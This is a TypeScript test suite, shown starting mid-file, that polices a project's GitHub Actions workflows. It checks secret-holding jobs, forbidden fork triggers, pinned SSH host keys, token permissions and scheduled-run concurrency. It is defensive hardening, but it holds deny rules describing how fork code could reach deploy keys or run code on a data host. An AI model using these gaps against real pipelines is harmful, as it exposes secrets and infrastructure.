	/** Where `declared` comes from, for the fault message. */
	declaredBy: string;
	forbiddenTriggers: readonly string[];
	onlyTriggers?: readonly string[];
}
const SECRET_WORKFLOW = 'image-release.yml';
const SECRET_ENVIRONMENT = 'image-release';
/** Triggers that hand fork or unattended code to a job — none may fire the release workflow. */
const SECRET_FORBIDDEN_TRIGGERS = [
	'pull_request',
	'pull_request_target',
	'workflow_run',
	'schedule',
];
/**
 * The nightly full gate of the internal remote (2026-10-10): the ONE job of nightly.yml that
 * fetches gitdedalo/master over SSH. Its names are declared HERE — there is no registry file
 * for them; the runbook (engineering/CI.md, The nightly full gate) names the same three.
 */
const NIGHTLY_SECRET_WORKFLOW = 'nightly.yml';
const NIGHTLY_SECRET_ENVIRONMENT = 'gitdedalo-nightly';
const NIGHTLY_SECRET_JOB = 'full_gate';
const NIGHTLY_SECRETS = ['GITDEDALO_DEPLOY_KEY', 'GITDEDALO_KNOWN_HOSTS', 'GITDEDALO_URL'] as const;

function secretCarveOuts(releaseDeclared: readonly string[]): SecretCarveOut[] {
	return [
		{
			workflow: SECRET_WORKFLOW,
			environment: SECRET_ENVIRONMENT,
			job: null,
			declared: releaseDeclared,
			declaredBy: 'engineering/image_registries.json',
			forbiddenTriggers: SECRET_FORBIDDEN_TRIGGERS,
		},
		{
			workflow: NIGHTLY_SECRET_WORKFLOW,
			environment: NIGHTLY_SECRET_ENVIRONMENT,
			job: NIGHTLY_SECRET_JOB,
			declared: NIGHTLY_SECRETS,
			declaredBy: 'NIGHTLY_SECRETS (this gate)',
			forbiddenTriggers: ['pull_request', 'pull_request_target', 'workflow_run', 'push'],
			onlyTriggers: ['schedule', 'workflow_dispatch'],
		},
	];
}

/**
 * Every secret reference under a parsed node: its name, or `?` when the expression is not a
 * plain name — and for `secrets: inherit`, which hands a called workflow all of them.
 */
function secretReferences(node: unknown): string[] {
	return [
		...expressions(node)
			.filter((expression) => /\bsecrets\b/i.test(expression))
			.map((expression) => /^\s*secrets\.(\w+)\s*$/i.exec(expression)?.[1] ?? '?'),
		...valuesOfKey(node, 'secrets')
			.filter((value) => value.trim().toLowerCase() === 'inherit')
			.map(() => '?'),
	];
}

/**
 * Rule 11's judge, PURE: the faults of one workflow file's secret references. Outside the
 * carve-out workflows every reference is a fault; inside one, a reference outside its
 * environment-bound job (or outside its named job), a name it does not declare, and a
 * forbidden (or not-allowed) trigger on the file are faults. Read from the PARSED workflow
 * (RCZ-297): GitHub honours every YAML spelling of a trigger, a job key or an environment.
 */
function secretReferenceFaults(
	file: string,
	src: string,
	carveOuts: readonly SecretCarveOut[],
): string[] {
	const carve = carveOuts.find((row) => row.workflow === file);
	if (carve === undefined)
		return secretReferences(parseWorkflow(src)).map(
			(name) => `${file}: references secret '${name}'`,
		);
	const triggers = workflowTriggers(src);
	const faults = carve.forbiddenTriggers
		.filter((trigger) => triggers.includes(trigger))
		.map((trigger) => `${file}: holds secrets AND is triggered by \`${trigger}\``);
	if (carve.onlyTriggers !== undefined)
		for (const trigger of triggers.filter(
			(t) => !carve.onlyTriggers?.includes(t) && !carve.forbiddenTriggers.includes(t),
		))
			faults.push(
				`${file}: holds secrets AND is triggered by \`${trigger}\` (only ${carve.onlyTriggers.join(', ')})`,
			);
	const { jobs: _jobs, ...header } = parseWorkflow(src);
	for (const name of secretReferences(header))
		faults.push(`${file}: secret '${name}' outside any job`);
	for (const [id, job] of workflowJobs(src)) {
		const names = secretReferences(job);
		if (names.length === 0) continue;
		if (carve.job !== null && id !== carve.job)
			faults.push(
				`${file} job '${id}': references ${names.join(', ')} — only job '${carve.job}' may`,
			);
		if (jobEnvironment(job) !== carve.environment)
			faults.push(
				`${file} job '${id}': references ${names.join(', ')} without \`environment: ${carve.environment}\``,
			);
		for (const name of names.filter((n) => !carve.declared.includes(n)))
			faults.push(`${file} job '${id}': secret '${name}' is not declared by ${carve.declaredBy}`);
	}
	return faults;
}

/**
 * Rule 17's judge, PURE over the two texts it binds, so the controls can hand it
 * mutated copies of the real files and watch each fault appear.
 *
 * The push gate (hermetic.sh) is allowed to defer the TIME-BASED checks — the
 * dependency-audit stage runs `--changed-since <base>` and the vendor tripwire's
 * calendar legs are dropped by DEDALO_VENDOR_DATED_CHECKS=0 — ONLY because
 * .github/workflows/nightly.yml runs them unconditionally. So a deferral without
 * that home is red, and so is a home that cannot fail, cannot report, or hands a
 * write token to code it runs.
 */
function nightlyFaults(nightly: string | null, hermetic: string): string[] {
	const faults: string[] = [];
	const hermeticCode = hermetic
		.split('\n')
		.map((l) => l.trim())
		.filter((l) => l !== '' && !l.startsWith('#'));
	const auditStage = hermeticCode.find((l) => /^bun run scripts\/ci\/audit\.ts\b/.test(l));
	const defersAudit = auditStage?.includes('--changed-since') === true;
	const dropsDated = hermeticCode.some((l) => /^export DEDALO_VENDOR_DATED_CHECKS=/.test(l));
	if (auditStage === undefined)
		faults.push(
			'hermetic.sh runs no `bun run scripts/ci/audit.ts` stage — the ratchet runs on no push',
		);
	if (dropsDated && !hermeticCode.includes('export DEDALO_VENDOR_DATED_CHECKS=0'))
		faults.push('hermetic.sh sets DEDALO_VENDOR_DATED_CHECKS to something other than 0');
	if (!defersAudit && !dropsDated) return faults; // nothing deferred, nothing owed
	if (nightly === null) {
		faults.push(
			'hermetic.sh defers the time-based checks (--changed-since / DEDALO_VENDOR_DATED_CHECKS=0) but .github/workflows/nightly.yml does not exist — they run NOWHERE',
		);
		return faults;
	}

	// (a) triggers: a schedule and a manual dispatch; never a push or PR event.
	const triggers = workflowTriggers(nightly);
	if (
		!triggers.includes('schedule') ||
		!/^\s*-\s*cron:\s*["']?[^"'\s][^"']*["']?\s*$/m.test(nightly)
	)
		faults.push(
			'nightly.yml: no `schedule` with a cron — the time-based checks never run by themselves',
		);
	if (!triggers.includes('workflow_dispatch'))
		faults.push(
			'nightly.yml: no `workflow_dispatch` — the issue path cannot be rehearsed on demand',
		);
	for (const banned of ['push', 'pull_request', 'pull_request_target', 'workflow_run'])
		if (triggers.includes(banned))
			faults.push(
				`nightly.yml: triggered by \`${banned}\` — its report job holds issues: write, which fork or push code must never reach, and a push trigger would make it a push gate again`,
			);

	// (b) top-level token: read-only.
	const top = nightly.match(/^permissions:([^\n]*)((?:\n[ \t]+[^\n]*)*)/m);
	if (top === null) faults.push('nightly.yml: no top-level permissions block');
	else if (/write/.test(`${top[1]}${top[2]}`))
		faults.push(
			'nightly.yml: the TOP-LEVEL permissions grant a write scope — widen only the report job',
		);

	const jobs = jobBlocks(nightly);
	const codeOf = (block: string) =>
		block
			.split('\n')
			.map((l) => l.trim())
			.filter((l) => l !== '' && !l.startsWith('#'));

	// (c) exactly one job widens, only to issues: write, and it runs no repository code.
	const writers = [...jobs].filter(
		([, block]) => /^\s{4}permissions:/m.test(block) && /:\s*write\b/.test(block),
	);
	if (writers.length !== 1)
		faults.push(
			`nightly.yml: ${writers.length} jobs declare a write scope — exactly one (the report) may`,
		);
	for (const [id, block] of writers) {
		const scopes = [...block.matchAll(/^\s{6}([a-z-]+):\s*(read|write|none)\s*$/gm)].map(
			(m) => `${m[1]}: ${m[2]}`,
		);
		const writes = scopes.filter((scope) => scope.endsWith('write'));
		if (writes.join() !== 'issues: write')
			faults.push(
				`nightly.yml job '${id}': writes ${writes.join(', ') || 'nothing'} — only issues: write is needed`,
			);
		const code = codeOf(block);
		if (code.some((l) => /uses:\s*actions\/checkout@/.test(l)))
			faults.push(`nightly.yml job '${id}': holds a write token AND checks out the repository`);
		if (
			code.some((l) => /^(?:[A-Z0-9_]+=\S*\s+)*(?:bun|bunx|node|npm|npx)\b|^bash scripts\//.test(l))
		)
			faults.push(`nightly.yml job '${id}': holds a write token AND runs repository code`);
		if (!code.some((l) => /^if:\s*(?:\$\{\{\s*)?always\(\)/.test(l)))
			faults.push(
				`nightly.yml job '${id}': not \`if: always()\` — a red check skips it, and the red night files no issue`,
			);
	}

	// (d) the audit runs forced, network-required, summarised — and its verdict is the run's.
	const auditJob = [...jobs].find(([, block]) =>
		codeOf(block).some((l) => /^bun run scripts\/ci\/audit\.ts\b/.test(l)),
	);
	if (auditJob === undefined) {
		faults.push('nightly.yml: no job runs `bun run scripts/ci/audit.ts`');
		return faults;
	}
	const [auditJobId, auditBlock] = auditJob;
	const auditCode = codeOf(auditBlock);
	const invocation = auditCode.find((l) => /^bun run scripts\/ci\/audit\.ts\b/.test(l)) as string;
	for (const flag of ['--force', '--require-network', '--summary'])
		if (!invocation.includes(flag))
			faults.push(`nightly.yml: the audit invocation lacks ${flag} — \`${invocation}\``);
	if (invocation.includes('--changed-since'))
		faults.push(
			'nightly.yml: the audit invocation passes --changed-since — the nightly would skip too',
		);
	if (auditCode.some((l) => /^(?:-\s+)?continue-on-error:/.test(l)))
		faults.push(
			`nightly.yml job '${auditJobId}': continue-on-error — a red audit would be a green run`,
		);
	if (/\|\|/.test(invocation)) {
		// Captured, so it must be CARRIED: written to the step's outputs and exited with.
		const captured = invocation.match(/\|\|\s*([A-Za-z_]+)=\$\?\s*$/)?.[1];
		const stepId = auditBlock
			.split(/\n(?= {6}- )/)
			.find((step) => step.includes('bun run scripts/ci/audit.ts'))
			?.match(/^\s*id:\s*([\w-]+)\s*$/m)?.[1];
		// Three links, each observable: the step writes `<v>=$<v>` to its outputs, some
		// env key binds `steps.<id>.outputs.<v>`, and a later step's whole payload is
		// `exit "$<that key>"`.
		const text = auditCode.join('\n');
		const envKey =
			captured === undefined || stepId === undefined
				? undefined
				: text.match(
						new RegExp(
							`^([A-Z_]+):\\s*\\$\\{\\{\\s*steps\\.${stepId}\\.outputs\\.${captured}\\s*\\}\\}$`,
							'm',
						),
					)?.[1];
		const carried =
			captured !== undefined &&
			envKey !== undefined &&
			auditCode.some((l) => l.includes(`${captured}=$${captured}`)) &&
			auditCode.some((l) => new RegExp(`^(?:-\\s+)?run:\\s*exit "?\\$${envKey}"?$`).test(l));
		if (!carried)
			faults.push(
				`nightly.yml job '${auditJobId}': the audit's status is captured (\`${invocation}\`) but never carried to an \`exit\` — a red audit would be a green run`,
			);
	}
	return faults;
}

/** Rule 7e: an `environment:` that IS an input expression, whatever its YAML form. */
function namesEnvironmentFromInput(job: YamlMap): boolean {
	return /^\$\{\{\s*(?:github\.event\.)?inputs\.[\w-]+\s*\}\}$/.test(jobEnvironment(job) ?? '');
}

/** The `run: |` payload of the step with `id: <stepId>` inside a job block, dedented. */
function stepRunBlock(jobBlock: string, stepId: string): string | null {
	const step = jobBlock
		.split(/\n(?= {6}- )/)
		.find((chunk) => new RegExp(`^\\s*id:\\s*${stepId}\\s*$`, 'm').test(chunk));
	if (step === undefined) return null;
	const lines = step.split('\n');
	const at = lines.findIndex((l) => /^ {8}run:\s*\|\s*$/.test(l));
	if (at === -1) return null;
	const body: string[] = [];
	for (const line of lines.slice(at + 1)) {
		if (line.trim() !== '' && !line.startsWith('          ')) break;
		body.push(line.slice(10));
	}
	return `${body.join('\n')}\n`;
}

/** The hook's INTERNAL_REMOTE_IDS (empty when the line is absent or blank). */
function hookInternalIds(hook: string): string[] {
	return (hook.match(/^INTERNAL_REMOTE_IDS='([^']*)'$/m)?.[1] ?? '')
		.split(/\s+/)
		.filter((id) => id !== '');
}

/**
 * Rule 20's judge, PURE over the hook and nightly.yml. The pre-push hook gates an INTERNAL
 * push hermetic-only — honest only while nightly.yml's `full_gate` job runs the FULL gate
 * on the internal remote's master, carries its red to the run's verdict, reports it, and
 * reaches the remote with a pinned host key. A hook with no internal identity owes nothing.
 */
function internalDowngradeFaults(hook: string, nightly: string | null): string[] {
	if (hookInternalIds(hook).length === 0) return [];
	if (nightly === null)
		return ['the pre-push hook downgrades internal pushes but nightly.yml does not exist'];
	const faults: string[] = [];
	const jobs = jobBlocks(nightly);
	const full = jobs.get('full_gate');
	if (full === undefined)
		return [
			'nightly.yml has no `full_gate` job — internal pushes are hermetic-only and db/instance run NOWHERE for them',
		];
	const code = full
		.split('\n')
		.map((l) => l.trim())
		.filter((l) => l !== '' && !l.startsWith('#'));
	const gate = code.find((l) => /^bun run ci:local\b/.test(l));
	if (gate === undefined) faults.push('nightly.yml full_gate: no `bun run ci:local` line');
	else {
		for (const flag of ['--docker', '--hermetic', '--db', '--instance', '--ref'])
			if (!new RegExp(`(^|\\s)${flag}(\\s|$)`).test(gate))
				faults.push(`nightly.yml full_gate: the gate lacks ${flag} — \`${gate}\``);
		if (/\s--base\s/.test(gate))
			faults.push('nightly.yml full_gate: --base makes the run a pull_request, not the push gate');
		if (!/\|\|\s*rc=\$\?\s*$/.test(gate))
			faults.push('nightly.yml full_gate: the gate status is not captured as `|| rc=$?`');
	}
	if (!code.some((l) => /rc=\$rc/.test(l)))
		faults.push('nightly.yml full_gate: the gate rc is never written to the step outputs');
	const exitStep =
		/^ {10}RC:\s*\$\{\{\s*steps\.gate\.outputs\.rc\s*\}\}\s*$/m.test(full) &&
		/^ {8}run:\s*exit "\$RC"\s*$/m.test(full);
	if (!exitStep)
		faults.push(
			'nightly.yml full_gate: the gate rc is not carried to an `exit "$RC"` step — a red full gate would be a green run',
		);
	if (code.some((l) => /^continue-on-error:/.test(l)))
		faults.push('nightly.yml full_gate: continue-on-error — a red full gate would be a green run');
	if (/^ {4}if:/m.test(full))
		faults.push('nightly.yml full_gate: a job-level `if:` — the nightly could skip it silently');
	if (code.some((l) => /ssh-keyscan/.test(l)))
		faults.push('nightly.yml full_gate: ssh-keyscan — the host key must be PINNED, never fetched');
	if (!/StrictHostKeyChecking=yes/.test(full) || /StrictHostKeyChecking=(no|accept-new)/.test(full))
		faults.push('nightly.yml full_gate: ssh does not run with StrictHostKeyChecking=yes');
	const report = jobs.get('report');
	if (report === undefined || !/^ {4}needs:.*\bfull_gate\b/m.test(report))
		faults.push('nightly.yml report: does not need full_gate — a red full gate files no issue');
	else
		for (const read of ['needs.full_gate.result', 'needs.full_gate.outputs.sha'])
			if (!report.includes(read)) faults.push(`nightly.yml report: never reads ${read}`);
	return faults;
}

/**
 * Rule 21's evaluator: the GitHub expression subset our `concurrency` blocks use — `${{ … }}`
 * interpolation, `github.*` lookups, '…' literals, true/false, ==, !=, && and || (JavaScript's
 * operand-returning semantics, which GitHub's match), parentheses. Anything else THROWS: a new
 * spelling reds the rule until the evaluator learns it, never passes it unread.
 */
type ExprValue = string | boolean;
function evaluateGithubExpression(expression: string, github: Record<string, string>): ExprValue {
	const tokens = expression.match(/'(?:[^']|'')*'|==|!=|&&|\|\||[()]|[A-Za-z_][\w.]*|\S/g) ?? [];
	let at = 0;
	const peek = () => tokens[at];
	const take = (want?: string) => {
		const token = tokens[at++];
		if (token === undefined || (want !== undefined && token !== want))
			throw new Error(`rule 21: expected ${want ?? 'a token'} in \`${expression}\``);
		return token;
	};
	const atom = (): ExprValue => {
		const token = take();
		if (token === '(') {
			const inner = or();
			take(')');
			return inner;
		}
		if (token.startsWith("'")) return token.slice(1, -1).replace(/''/g, "'");
		if (token === 'true' || token === 'false') return token === 'true';
		if (token.startsWith('github.') && Object.hasOwn(github, token.slice(7)))
			return github[token.slice(7)] as string;
		throw new Error(`rule 21: \`${token}\` is outside the evaluated subset (\`${expression}\`)`);
	};
	const comparison = (): ExprValue => {
		const left = atom();
		const op = peek();
		if (op !== '==' && op !== '!=') return left;
		take();
		const right = atom();
		return op === '==' ? left === right : left !== right;
	};
	const and = (): ExprValue => {
		let value = comparison();
		while (peek() === '&&') {
			take();
			const right = comparison();
			value = value ? right : value;
		}
		return value;
	};
	const or = (): ExprValue => {
		let value = and();
		while (peek() === '||') {
			take();
			const right = and();
			value = value ? value : right;
		}
		return value;
	};
	const value = or();
	if (at !== tokens.length) throw new Error(`rule 21: trailing tokens in \`${expression}\``);
	return value;
}

/** A `concurrency` value (a template with `${{ … }}`, or a YAML boolean) for one event. */
function concurrencyValue(value: unknown, github: Record<string, string>): ExprValue {
	if (typeof value === 'boolean') return value;
	if (typeof value !== 'string')
		throw new Error(`rule 21: unreadable value ${JSON.stringify(value)}`);
	const whole = /^\$\{\{(.*)\}\}$/s.exec(value.trim());
	if (whole) return evaluateGithubExpression((whole[1] as string).trim(), github);
	return value.replace(/\$\{\{(.*?)\}\}/gs, (_, inner: string) =>
		String(evaluateGithubExpression(inner.trim(), github)),
	);
}

/**
 * Rule 21's exemptions: a scheduled workflow whose runs MUST serialize with the scheduled
 * one. Sharing its group means a pending scheduled run can be REPLACED by a newer run of
 * that group (never cancelled in progress: an exemption covers `shares`, never `cancels`).
 */
const SERIALIZED_SCHEDULES: Record<string, string> = {
	'ci-image.yml':
		"one publisher at a time — master and v7 receiving one commit would race to write the same tags. The cost, stated: a pending weekly run replaced by a newer push or dispatch builds WITH the layer cache (no-cache is schedule-only), so that week's distro-package refresh is lost until the next Monday",
	'nightly.yml':
		'one vendor-window report per ref at a time — two would open duplicate issues; a pending scheduled check replaced by a queued dispatch runs the same check',
};

/** The runs rule 21 simulates, per event; a second scheduled run included. */
const RULE21_RUNS: Record<string, Record<string, string>[]> = {
	pull_request: [{ event_name: 'pull_request', ref: 'refs/pull/7/merge', sha: 'p7', run_id: '1' }],
	push: [{ event_name: 'push', ref: 'refs/heads/master', sha: 's1', run_id: '2' }],
	workflow_dispatch: [
		{ event_name: 'workflow_dispatch', ref: 'refs/heads/master', sha: 's1', run_id: '3' },
	],
	schedule: [
		{ event_name: 'schedule', ref: 'refs/heads/master', sha: 's1', run_id: '4' },
		{ event_name: 'schedule', ref: 'refs/heads/master', sha: 's1', run_id: '5' },
	],
};

/**
 * Every run of a scheduled workflow that lands in a scheduled run's concurrency group:
 * `cancels` (its cancel-in-progress is true) or `shares` (it may replace the scheduled
 * run while that one is pending). An event outside RULE21_RUNS, an expression outside
 * the evaluated subset, or a job-level `concurrency` THROWS — never read as no fault.
 */
function scheduledRunFaults(
	file: string,
	src: string,
): { kind: 'cancels' | 'shares'; text: string }[] {
	for (const [id, job] of workflowJobs(src))
		if (job.concurrency !== undefined)
			throw new Error(
				`${file}: job '${id}' has a job-level concurrency block — rule 21 does not evaluate those`,
			);
	const triggers = workflowTriggers(src);
	const unknown = triggers.filter((name) => RULE21_RUNS[name] === undefined);
	if (unknown.length > 0)
		throw new Error(`${file}: rule 21 does not model the event(s) ${unknown.join(', ')}`);
	const concurrency = parseWorkflow(src).concurrency;
	if (concurrency === undefined) return [];
	const block =
		typeof concurrency === 'string'
			? { group: concurrency, 'cancel-in-progress': false }
			: (concurrency as Record<string, unknown>);
	const group = (github: Record<string, string>) => String(concurrencyValue(block.group, github));
	const cancels = (github: Record<string, string>) =>
		Boolean(concurrencyValue(block['cancel-in-progress'] ?? false, github));
	const [first] = RULE21_RUNS.schedule as Record<string, string>[];
	const scheduledGroup = group(first as Record<string, string>);
	const faults: { kind: 'cancels' | 'shares'; text: string }[] = [];
	const others = triggers.flatMap((name) => RULE21_RUNS[name] as Record<string, string>[]);
	// every simulated run once — the second scheduled run is among `others` (schedule is a trigger)
	for (const run of others.filter((each) => each !== first)) {
		if (group(run) !== scheduledGroup) continue;
		const kind = cancels(run) ? 'cancels' : 'shares';
		faults.push({
			kind,
			text: `${file}: a ${run.event_name} run (group '${scheduledGroup}') ${kind === 'cancels' ? 'cancels the scheduled run' : 'may replace the scheduled run while it is pending'}`,
		});
	}
	return faults;
}

describe('CI workflow tripwire', () => {
	test('every GitHub workflow using setup-bun pins via bun-version-file, never inline', () => {
		for (const { rel, src } of allWorkflows) {
			if (!src.includes('setup-bun')) continue;
			expect(src, `${rel}: setup-bun must use bun-version-file: .bun-version`).toContain(
				'bun-version-file: .bun-version',
			);
			expect(src, `${rel}: inline bun-version would drift from the .bun-version pin`).not.toMatch(
				/bun-version:\s/,
			);
		}
	});

	// Rule 5 — the public-repo security posture, mechanically.
	test('NO self-hosted job lives in .github/workflows/ (public repo — fork PRs would get RCE on the data host)', () => {
		const offenders = workflowFiles.flatMap((f) =>
			foreignRunners(read(join('.github', 'workflows', f))).map((label) => `${f}: ${label}`),
		);
		expect(
			offenders,
			'dedalia-org/dedalo is PUBLIC. A `runs-on: self-hosted` job here executes fork-PR code on the Mac that holds ../private/.env and the live matrix Postgres. Move it to .github/workflows-selfhosted/ (inert; GitHub executes only .github/workflows/). If the repo ever goes private again, retire this rule deliberately — do not just delete it:',
		).toEqual([]);
	});

	/**
	 * Rule 6 — hermetic.sh stubs EVERY required-no-default config key.
	 *
	 * The bug this exists to prevent (2026-07-11, the first real CI run): hermetic.sh
	 * stubbed 5 of the 8 required keys. On a developer machine the missing three were
	 * silently satisfied by ../private/.env, so the script passed locally and died on
	 * the bare runner with `Missing required config key 'PROJECTS_DEFAULT_LANGS'` (that key's name then). A
	 * hermetic script that reads a file it swears it does not read is not hermetic —
	 * and only CI could tell us. Now the stub list cannot drift from the catalog.
	 */
	test('every hosted tier script stubs every required-no-default config key (following its source lines)', () => {
		const required = new Set(
			Object.entries(CONFIG_CATALOG)
				.filter(([, entry]) => entry.required === true)
				.map(([key]) => key),
		);
		expect(
			required.size,
			'no required config keys in the catalog — src/config/catalog/ moved or lost its `required` flags',
		).toBeGreaterThan(0);

		// Control for the source-following: the db tier's stubs live in the file it
		// sources, so a reader that does not follow `source` sees none of them.
		expect(
			/^\s*: "\$\{DB_HOST:=/m.test(read('scripts/ci/db_tier.sh')),
			'db_tier.sh assigns DB_HOST inline again — the composition moved to hosted_env.sh; keep one copy',
		).toBe(false);
		expect(/^\s*: "\$\{DB_HOST:=/m.test(effectiveSource('scripts/ci/db_tier.sh'))).toBe(true);

		const scripts = hostedTierScripts();
		expect(scripts.length).toBeGreaterThanOrEqual(3);
		for (const script of scripts) {
			const src = effectiveSource(script);
			// A key counts as stubbed iff it is ASSIGNED and EXPORTED. The old grammar
			// (`${KEY:[=-]`) credited any `${KEY:-fallback}` READ anywhere in the file:
			// the DEDALO_APPLICATION_LANGS if-block passed only through its guard's
			// `[ -z "${…:-}" ]`, while the assignment and the export were invisible to
			// it. So deleting that block while any diagnostic `${KEY:-}` read survived
			// would have kept this gate green and killed the bare runner at module
			// init — the exact 2026-07-11 class this rule exists to prevent.
			//
			// Two assignment forms are accepted (`: "${KEY:=…}"` and a line-start
			// `KEY=…`, which is the if-block body), and the key must additionally
			// reach an `export` line: the catalog reads process.env, and an
			// unexported shell variable never gets there.
			const assigned = new Set(
				[
					...src.matchAll(/^\s*: "\$\{([A-Z0-9_]+):=/gm),
					...src.matchAll(/^\s*([A-Z0-9_]+)=/gm),
				].map((m) => m[1] as string),
			);
			const exported = new Set(
				[...src.matchAll(/^\s*export\s+(.+)$/gm)].flatMap((m) =>
					(m[1] as string).split(/\s+/).map((token) => token.split('=')[0] as string),
				),
			);
			const unstubbed = [...required]
				.filter((key) => !(assigned.has(key) && exported.has(key)))
				.sort();
			expect(
				unstubbed,
				`Required config keys not assigned-and-exported in ${script} (or the scripts it sources). On a bare CI runner there is no ../private/.env, so the config catalog THROWS at module init and the whole tier dies (with cascading "Cannot access 'config' before initialization" TDZ noise). Add a harmless stub — it only has to parse — and put the key on an export line:`,
			).toEqual([]);
		}
	});

	// The self-hosted tier must stay IN THE REPO. Gitignoring it would (a) never reach
	// the private mirror, which is a push of this repo, and (b) make the pin/oracle
	// rules above pass vacuously over an empty list. It carries no secrets — only
	// `${{ secrets.X }}` names — so there is nothing to hide, and hiding it would only
	// remove it from review.
	test('the self-hosted tier is version-controlled and non-empty (never gitignored)', () => {
		expect(
			selfHostedFiles.length,
			'.github/workflows-selfhosted/ has no workflow YAML. It is the parked DB/parity/client tier — if it was deleted or gitignored, restore it: the private mirror receives it by PUSH, and this gate guards its bun pin + ORACLE_REQUIRED wiring.',
		).toBeGreaterThan(0);
		const stray = selfHostedFiles.filter(
			(f) => !targetsSelfHosted(read(join('.github', 'workflows-selfhosted', f))),
		);
		expect(
			stray,
			'Workflow in .github/workflows-selfhosted/ that targets no self-hosted runner — if it can run hosted, it belongs in .github/workflows/ where it will actually execute:',
		).toEqual([]);
	});

	// Rule 21 (P3-21).
	test("no run may share a scheduled run's concurrency group (EVALUATED per event)", () => {
		const scheduled = workflowFiles.filter((file) =>
			workflowTriggers(readFileSync(join(workflowDir, file), 'utf8')).includes('schedule'),
		);
		// the vacuity floor: the scanners and the nightly are scheduled, or the rule reads nothing
		expect(scheduled).toEqual(
			expect.arrayContaining(['security.yml', 'codeql.yml', 'nightly.yml']),
		);
		const offenders: string[] = [];
		const used = new Set<string>();
		for (const file of scheduled) {
			const faults = scheduledRunFaults(file, readFileSync(join(workflowDir, file), 'utf8'));
			const reason = SERIALIZED_SCHEDULES[file];
			if (reason !== undefined && faults.length > 0 && faults.every((f) => f.kind === 'shares')) {
				used.add(file);
				continue;
			}
			offenders.push(...faults.map((f) => f.text));
		}
		expect(
			offenders,
			"A scheduled run (the weekly secret scan, CodeQL's fresh queries, the nightly) that another run may cancel — or REPLACE while it is pending — is a scan that never runs. Give pull requests a group of their own (`github.ref`), pushes their commit (`github.sha`), every other run its id (`github.run_id`), and cancel pull requests only — ci.yml's shape:",
		).toEqual([]);
		expect(
			Object.keys(SERIALIZED_SCHEDULES).filter((file) => !used.has(file)),
			'SERIALIZED_SCHEDULES names a workflow whose scheduled run shares no group any more — delete the exemption:',
		).toEqual([]);
	});

	test('rule 21 controls: the evaluator reads a planted block the way GitHub would', () => {
		const planted = (
			concurrency: string,
			on = 'on:\n  push:\n    branches: [master]\n  pull_request:\n  schedule:\n    - cron: "1 1 * * 1"\n  workflow_dispatch:\n',
		) =>
			`${on}permissions:\n  contents: read\n${concurrency}jobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: "true"\n`;
		const kinds = (src: string) => scheduledRunFaults('planted.yml', src).map((f) => f.kind);
		// the pre-P3-21 scanners: push, dispatch and a second schedule share the master group and cancel
		expect(
			kinds(planted('concurrency:\n  group: x-${{ github.ref }}\n  cancel-in-progress: true\n')),
		).toEqual(['cancels', 'cancels', 'cancels']);
		// not cancelling is not enough: a pending scheduled run is REPLACED
		expect(
			kinds(planted('concurrency:\n  group: x-${{ github.ref }}\n  cancel-in-progress: false\n')),
		).toEqual(['shares', 'shares', 'shares']);
		// a static group: the pull request too (push, pull_request, the second schedule, dispatch)
		expect(kinds(planted('concurrency: x-static\n'))).toEqual([
			'shares',
			'shares',
			'shares',
			'shares',
		]);
		// ci.yml's shape: nothing
		expect(
			kinds(
				planted(
					"concurrency:\n  group: x-${{ github.event_name == 'pull_request' && github.ref || github.event_name == 'push' && github.sha || github.run_id }}\n  cancel-in-progress: ${{ github.event_name == 'pull_request' }}\n",
				),
			),
		).toEqual([]);
		// outside the evaluated subset, an unmodelled event, a job-level block: thrown, never read as green
		expect(() => kinds(planted('concurrency:\n  group: x-${{ inputs.tag }}\n'))).toThrow();
		expect(() =>
			kinds(
				planted(
					'concurrency: x\n',
					'on:\n  schedule:\n    - cron: "1 1 * * 1"\n  workflow_run:\n    workflows: [ci]\n',
				),
			),
		).toThrow(/workflow_run/);
		expect(() =>
			scheduledRunFaults(
				'planted.yml',
				planted('').replace(
					'    runs-on: ubuntu-latest\n',
					'    runs-on: ubuntu-latest\n    concurrency: j\n',
				),
			),
		).toThrow(/job-level/);
	});

	test('the scanners run on every branch ci.yml builds (rule 21)', () => {
		const pushBranches = (file: string): string[] => {
			const push = workflowEvents(readFileSync(join(workflowDir, file), 'utf8')).get('push');
			const branches = push?.branches;
			return Array.isArray(branches) ? branches.map(String) : [];
		};
		const active = pushBranches('ci.yml');
		expect(
			active.length,
			'ci.yml pushes on no branch — the rule would read nothing',
		).toBeGreaterThan(0);
		for (const scanner of ['security.yml', 'codeql.yml']) {
			expect(
				active.filter((branch) => !pushBranches(scanner).includes(branch)),
				`${scanner} does not scan a branch ci.yml builds (push.branches):`,
			).toEqual([]);
		}
	});

	// Rule 7 — least privilege. Binds to BOTH tiers: the self-hosted jobs are the ones
	// with real reach (they run on the data host), so an inherited write token there is
	// worse, not better.
	test('every workflow declares a top-level permissions block', () => {
		const offenders = allWorkflows
			.filter(({ src }) => {
				const doc = Bun.YAML.parse(src) as Record<string, unknown> | null;
				return doc === null || typeof doc !== 'object' || !Object.hasOwn(doc, 'permissions');
			})
			.map(({ rel }) => rel);
		expect(
			offenders,
			'A workflow with no top-level `permissions:` inherits the REPOSITORY default GITHUB_TOKEN scope — historically read/write on contents, i.e. push rights handed to every step of a job that only reads. Declare what the job actually needs (`permissions: {contents: read}` for all of ours except codeql.yml, which writes code-scanning alerts):',
		).toEqual([]);
	});

	// Rule 7b — the VALUE, not the presence (P2-21 / GATE-45). The rule above is
	// `!/^permissions:/m`, which is satisfied by `permissions: write-all` — the
	// single most permissive token GitHub offers, and the exact opposite of what
	// the rule exists to require. A matcher must match the invariant.
	// RCY-404: it read only the TOP-LEVEL block, so a job's own `permissions:
	// write-all` or `contents: write` passed. Now every block, top-level and each
	// job's, is read (permissionGrants), and every other write scope is held to
	// WRITE_SCOPE_ALLOWANCES per (workflow, holder) — exactly. Read from the PARSED
	// workflow: a line reader keyed on the bare `permissions:` spelling passed
	// `"permissions": write-all` / `permissions : write-all`, which GitHub honours.
	test('no workflow or job grants itself blanket write', () => {
		const faults: string[] = [];
		const writes: string[] = [];
		for (const { rel, src } of allWorkflows) {
			const seen = blanketWriteFaults(rel, src);
			faults.push(...seen.faults);
			writes.push(...seen.writes);
		}
		expect(
			faults,
			'A workflow token wider than the job needs is ambient push rights handed to every ' +
				`step, third-party actions included.\n  ${faults.join('\n  ')}`,
		).toEqual([]);
		expect(
			writes.sort(),
			'WRITE_SCOPE_ALLOWANCES must equal the write scopes the workflows declare — a stale entry is an allowance waiting for a grant nobody reviewed; delete it:',
		).toEqual(Object.keys(WRITE_SCOPE_ALLOWANCES).sort());
	});

